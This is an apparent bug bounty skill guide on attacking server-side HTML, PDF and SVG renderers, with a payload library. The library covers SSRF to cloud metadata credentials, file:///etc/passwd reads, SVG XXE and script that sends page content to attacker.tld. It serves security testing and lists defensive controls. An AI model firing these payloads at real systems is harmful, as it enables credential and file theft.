---
name: bb-server-side-rendering
description: "Server-rendered HTML/PDF: headless-browser SSRF, PDF-generator file read."
---

# Server-Side Rendering & SVG Image Abuse — Bug Bounty Skill

## Overview

To turn a user's content into a PDF, a screenshot, or a thumbnail, a server hands markup or a URL to a
**renderer** — and a renderer is a small browser. It resolves links, loads images, follows redirects, often
runs script, and can read local files. When the content is attacker-controlled, the renderer becomes a
request engine operating **from inside the network**, with reach the user never should have.

**The bug is not the markup. It is a renderer left free to resolve whatever the document points at.**

That reach is the whole point: a renderer running on a cloud instance can reach the metadata endpoint and
its credentials; a renderer inside a cluster reaches internal services an internet client never could.

### The capabilities to establish, per renderer

| Capability | What it enables |
|---|---|
| Fetches remote URLs | SSRF — internal services, cloud metadata |
| Follows redirects | bypass of a naive host allowlist |
| Resolves `file://` / other schemes | local file disclosure into the output |
| Loads external entities | XXE-style file read (see [xxe.md](xxe.md)) |
| Executes embedded script | reading the rendered page, exfiltration |
| External subresource loading | blind confirmation and exfiltration channel |

**The false-positive killer:** a renderer that resolves *nothing* external cannot be driven to fetch a URL
or read a file, no matter what the document contains. Name the renderer's capabilities before crafting a
document.

## Techniques & Methodology

### 1. Find every server-side render of untrusted content

Trace into the render call:

- **URL-to-document** features: "export this page as PDF", "screenshot this URL", "generate a preview",
  "archive this link", "print this invoice".
- **HTML or markdown to PDF/document** where any part of the input is attacker-influenced.
- **SVG rasterisation** — thumbnailing, avatar processing, image conversion.
- **Chart and report generators** that take a template or a dataset.
- **Indirect paths** where a library rasterises an SVG or a converter loads a page on your behalf.

### 2. Determine which capability the document reaches

For each renderer, test the capabilities in order of value:

**Remote fetch (SSRF).** Reference an internal address or metadata endpoint:

```html
<img src="http://169.254.169.254/latest/meta-data/iam/security-credentials/">
<iframe src="http://127.0.0.1:8080/admin"></iframe>
```

**Followed redirects.** A URL that passes a host allowlist and then redirects to an internal address
bypasses the check. The allowlist must be re-checked on the **resolved** address after each hop.

**File scheme (local file read into the output).**

```html
<img src="file:///etc/passwd">
<object data="file:///etc/passwd"></object>
```

**External entity (XML-based renderers — SVG, office documents).**

```xml
<?xml version="1.0"?>
<!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<svg xmlns="http://www.w3.org/2000/svg"><text>&xxe;</text></svg>
```

**Embedded script (reads the rendered page).**

```xml
<svg xmlns="http://www.w3.org/2000/svg">
  <script>fetch('https://attacker.tld/?d='+encodeURIComponent(document.body.innerHTML))</script>
</svg>
```

### 3. Determine whether the result returns or must be blind

- **Direct disclosure** — the fetched resource or read file lands in the generated document the attacker
  receives. Render a `/etc/passwd` reference and read it out of the PDF.
- **Blind** — the render happens but nothing is echoed. This is the common case, and the realistic path is:
  a **subresource or callback to a host you control** that proves the render reached out.

```html
<img src="https://COLLABORATOR.tld/render-happened">
```

Confirm with an OOB listener before concluding anything about a renderer you cannot read output from.

### 4. Exploit the renderer as a browser

Where the renderer executes script or has JS enabled, the request engine is also an execution engine. That
turns a render into an XSS-like primitive against the renderer's own origin, and — combined with a
`file://` read — into a local file disclosure:

```html
<script>
  // read a local file (browser-permitting) and exfiltrate
  fetch('file:///etc/passwd').then(r=>r.text())
    .then(t=>fetch('https://attacker.tld/?d='+encodeURIComponent(t)));
</script>
```

### 5. Check the confinement that actually closes it

- The renderer runs with **no network access**, or on an **egress-filtered** network blocking link-local
  and internal ranges.
- **Non-HTTP and `file://` schemes are blocked.**
- **Remote subresource loading and external entities are disabled.**
- **Script is disabled** in the renderer.
- Any user-supplied URL is resolved and **re-checked against an allowlist after redirects**.

Partial confinement is the norm — check each of the five, because disabling script alone leaves the SSRF,
file and entity paths open.

## Payload / Script Library

SSRF through a rendered document, to cloud metadata:

```html
<img src="http://169.254.169.254/latest/meta-data/iam/security-credentials/">
<iframe src="http://169.254.169.254/latest/meta-data/"></iframe>
```

Internal service reach:

```html
<img src="http://127.0.0.1:8080/admin">
<img src="http://10.0.0.5:9200/_cat/indices">
<img src="http://localhost:6379/">
```

Local file read into the output:

```html
<img src="file:///etc/passwd">
<object data="file:///etc/passwd"></object>
```

External entity in an SVG (XML renderers):

```xml
<?xml version="1.0"?>
<!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<svg xmlns="http://www.w3.org/2000/svg"><text>&xxe;</text></svg>
```

Blind confirmation — prove the render reached out:

```html
<img src="https://COLLABORATOR.tld/render-happened">
<link rel="stylesheet" href="https://COLLABORATOR.tld/css">
```

Script execution inside the renderer, reading the rendered page:

```html
<script>fetch('https://attacker.tld/?d='+encodeURIComponent(document.body.innerHTML))</script>
```

Redirect to bypass a host allowlist:

```
https://allowed.tld/redirect?to=http://169.254.169.254/latest/meta-data/
```

## Tools

- **An OOB listener (collaborator / interactsh / your own host)** — the primary confirmation tool, because
  the render is usually blind.
- **Burp Suite** — capture the render request and substitute the markup or URL.
- **A PDF/text extractor** (`pdftotext`, `strings`) — to read a fetched resource out of a generated PDF.
- **A local test instance of the renderer** — headless Chromium, wkhtmltopdf, ImageMagick, and the
  common document converters each have documented capability differences; test them offline.
- **A cloud metadata path checklist** — AWS/GCP/Azure endpoint forms, so you test the one that matches.
- **A file-scheme probe list** — `/etc/passwd`, `/etc/hostname`, application config paths, and the
  platform equivalents.

## Testing Checklist

- [ ] Enumerate every feature that renders user content or a user URL server-side.
- [ ] Include SVG rasterisation, thumbnailing and document conversion.
- [ ] Determine the renderer and its capabilities (network, redirects, schemes, entities, script).
- [ ] Test a remote fetch to an internal address and to cloud metadata.
- [ ] Test a redirect from an allowed host to an internal one.
- [ ] Test `file://` and other local schemes for output disclosure.
- [ ] Test external entities where the renderer parses XML.
- [ ] Determine whether disclosure is direct (in the output) or blind.
- [ ] Use an OOB listener for the blind case.
- [ ] Test embedded script for reading the rendered page.
- [ ] Check each of the five confinement controls individually.
- [ ] Read a fetched resource out of the generated document where possible.

## Notes & Edge Cases

- **"It only accepts images" is not a defence.** An SVG is markup with external references and script;
  rasterising it server-side hands it to a renderer exactly like HTML.
- **"We validate the URL host" is defeated by a redirect.** A validated host can redirect to an internal
  address the renderer follows. The check must run on the resolved address after every hop.
- **"The renderer returns only a PDF"** means test the blind path — a subresource or callback to a
  controlled host proves the fetch and carries exfiltration.
- **"Script is disabled, so it is safe"** closes one capability; remote fetches, file schemes and external
  entities remain unless each is disabled separately.
- **"It runs in our cluster, not the internet"** is the problem, not a mitigation: from inside the network
  it reaches internal services and cloud metadata an internet client never could.
- **The metadata endpoint is usually the prize.** A renderer that fetches an arbitrary URL from a cloud
  instance reaches IAM credentials unless egress is filtered.
- **Blind is the common case — do not conclude "not vulnerable" from an empty output.** Confirm with an OOB
  listener before deciding.
- **PDF generators and image converters are separate renderers with separate capabilities.** Finding one
  closed does not mean the others are; test each.
- **This class overlaps SSRF, XXE and file-upload deliberately** — the renderer is the common sink, and the
  reach analysis is what makes it distinct.
